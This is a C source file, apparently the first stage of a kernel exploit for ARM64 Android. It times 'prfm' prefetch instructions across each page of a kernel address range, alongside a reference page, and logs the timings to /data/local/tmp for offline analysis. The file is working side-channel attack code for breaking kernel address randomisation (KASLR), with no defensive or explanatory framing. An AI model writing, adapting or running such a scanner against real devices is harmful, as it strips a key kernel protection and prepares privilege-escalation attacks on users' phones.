// stage1_norm.c — 交错参照归一化扫描：
//   每页：syscall(getpid) 烤热 -> 测候选页 a -> 测参照页 r（同批内交替），输出 a,r 供离线分析
// 参照页参数 ref 固定为某个“普通映射”页（默认 0xffffff8000000000）。
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <unistd.h>
#include <sched.h>
#include <sys/syscall.h>

static inline uint64_t ctr(void){ uint64_t v; __asm__ volatile("mrs %0, cntvct_el0":"=r"(v)); return v; }
static inline void prfm(uint64_t a){ __asm__ volatile("prfm pldl1keep, [%0]"::"r"(a)); }
static int REPS=200;
static int batch(uint64_t a){ uint64_t t0=ctr(); for(int i=0;i<REPS;i++) prfm(a); return (int)(ctr()-t0); }
static int min2(uint64_t a){ int x=batch(a), y=batch(a); return x<y?x:y; }

int main(int argc,char**argv){
    uint64_t lo=0xffffff8008000000ULL, hi=0xffffff805b300000ULL;
    uint64_t ref=0xffffff8000000000ULL;
    if(argc>2){ lo=strtoull(argv[1],0,0); hi=strtoull(argv[2],0,0);}
    if(argc>3) ref=strtoull(argv[3],0,0);
    if(argc>4) REPS=atoi(argv[4]);
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(0,&set); sched_setaffinity(0,sizeof(set),&set);

    FILE *f = fopen("/data/local/tmp/norm.txt","w");
    for(uint64_t a=lo; a<hi; a+=0x1000){
        syscall(SYS_getpid);
        int x = min2(a);
        int r = min2(ref);
        fprintf(f,"%016llx %d %d\n",(unsigned long long)a,x,r);
    }
    fclose(f);
    printf("done\n");
    return 0;
}
